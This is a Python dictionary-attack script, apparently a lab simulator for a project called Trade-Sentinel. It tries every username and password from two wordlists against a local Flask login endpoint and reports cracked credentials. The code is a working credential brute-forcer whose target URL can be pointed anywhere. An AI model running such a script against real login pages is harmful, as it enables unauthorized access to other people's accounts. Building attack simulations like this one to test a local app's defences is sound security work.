"""
Brute-Force Attack Simulator -- Hydra-Style
Reads users.txt and passwords.txt, attempts all combinations against the Flask login.
Detects successful logins by checking for absence of "Invalid" in the response.
"""

import requests
import time
import os
import sys
import io
from datetime import datetime

# Force UTF-8 output on Windows
sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding="utf-8", errors="replace")

# --- Configuration ---
TARGET_URL = "http://127.0.0.1:5000/login"
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
USERS_FILE = os.path.join(SCRIPT_DIR, "users.txt")
PASSWORDS_FILE = os.path.join(SCRIPT_DIR, "passwords.txt")

# --- Colors (ANSI) ---
GREEN  = "\033[92m"
RED    = "\033[91m"
CYAN   = "\033[96m"
YELLOW = "\033[93m"
BOLD   = "\033[1m"
DIM    = "\033[2m"
RESET  = "\033[0m"


def load_wordlist(filepath):
    """Load a wordlist file, returning a list of stripped non-empty lines."""
    with open(filepath, "r") as f:
        return [line.strip() for line in f if line.strip()]


def print_banner():
    """Print a Hydra-style banner."""
    print(f"""
{CYAN}{BOLD}+==============================================================+
|          TRADE-SENTINEL  BRUTE-FORCE  SIMULATOR              |
|              Hydra-Style Dictionary Attack                    |
+==============================================================+{RESET}

{DIM}[INFO]{RESET} Target ........: {YELLOW}{TARGET_URL}{RESET}
{DIM}[INFO]{RESET} Users file ....: {YELLOW}{USERS_FILE}{RESET}
{DIM}[INFO]{RESET} Passwords file : {YELLOW}{PASSWORDS_FILE}{RESET}
""")


def attempt_login(session, username, password):
    """
    Send a POST to the login endpoint.
    Returns True if login succeeded (response does NOT contain 'Invalid').
    """
    try:
        resp = session.post(
            TARGET_URL,
            data={"username": username, "password": password},
            allow_redirects=False,   # 302 redirect = success
        )
        # A successful login returns a 302 redirect to /dashboard
        if resp.status_code == 302:
            return True
        # A failed login contains the word "Invalid"
        if "Invalid" in resp.text:
            return False
        return False
    except requests.ConnectionError:
        print(f"\n{RED}[ERROR]{RESET} Cannot connect to {TARGET_URL}. Is the server running?")
        sys.exit(1)


def run_attack():
    """Execute the brute-force dictionary attack."""
    print_banner()

    users = load_wordlist(USERS_FILE)
    passwords = load_wordlist(PASSWORDS_FILE)

    total = len(users) * len(passwords)
    print(f"{DIM}[INFO]{RESET} Loaded {CYAN}{len(users)}{RESET} usernames and {CYAN}{len(passwords)}{RESET} passwords")
    print(f"{DIM}[INFO]{RESET} Total combinations: {CYAN}{total}{RESET}")
    print(f"{DIM}[INFO]{RESET} Attack started at: {CYAN}{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}{RESET}")
    print(f"\n{'-' * 62}\n")

    found = []
    attempt = 0
    start_time = time.time()

    for username in users:
        session = requests.Session()  # Fresh session per user
        for password in passwords:
            attempt += 1
            success = attempt_login(session, username, password)

            if success:
                print(f"  {GREEN}{BOLD}[FOUND]{RESET}  {GREEN}login: {BOLD}{username}{RESET}   {GREEN}password: {BOLD}{password}{RESET}")
                found.append((username, password))
                break  # Move to next user after first valid password
            else:
                print(f"  {DIM}[ATTEMPT {attempt:>4}/{total}]{RESET}  user: {YELLOW}{username:<12}{RESET}  pass: {DIM}{password}{RESET}  {RED}x{RESET}")

    elapsed = time.time() - start_time

    # --- Results Summary ---
    print(f"\n{'-' * 62}")
    print(f"\n{CYAN}{BOLD}[RESULTS]{RESET}  Attack completed in {CYAN}{elapsed:.2f}s{RESET}")
    print(f"{DIM}[INFO]{RESET}  Total attempts: {total}  |  Speed: {total / elapsed:.1f} attempts/sec\n")

    if found:
        print(f"  {GREEN}{BOLD}Cracked Credentials ({len(found)} found):{RESET}\n")
        print(f"  {'Username':<16} {'Password':<20}")
        print(f"  {'-' * 16} {'-' * 20}")
        for user, pw in found:
            print(f"  {GREEN}{BOLD}{user:<16}{RESET} {GREEN}{pw:<20}{RESET}")
    else:
        print(f"  {RED}No valid credentials found.{RESET}")

    print(f"\n{'-' * 62}\n")


if __name__ == "__main__":
    run_attack()
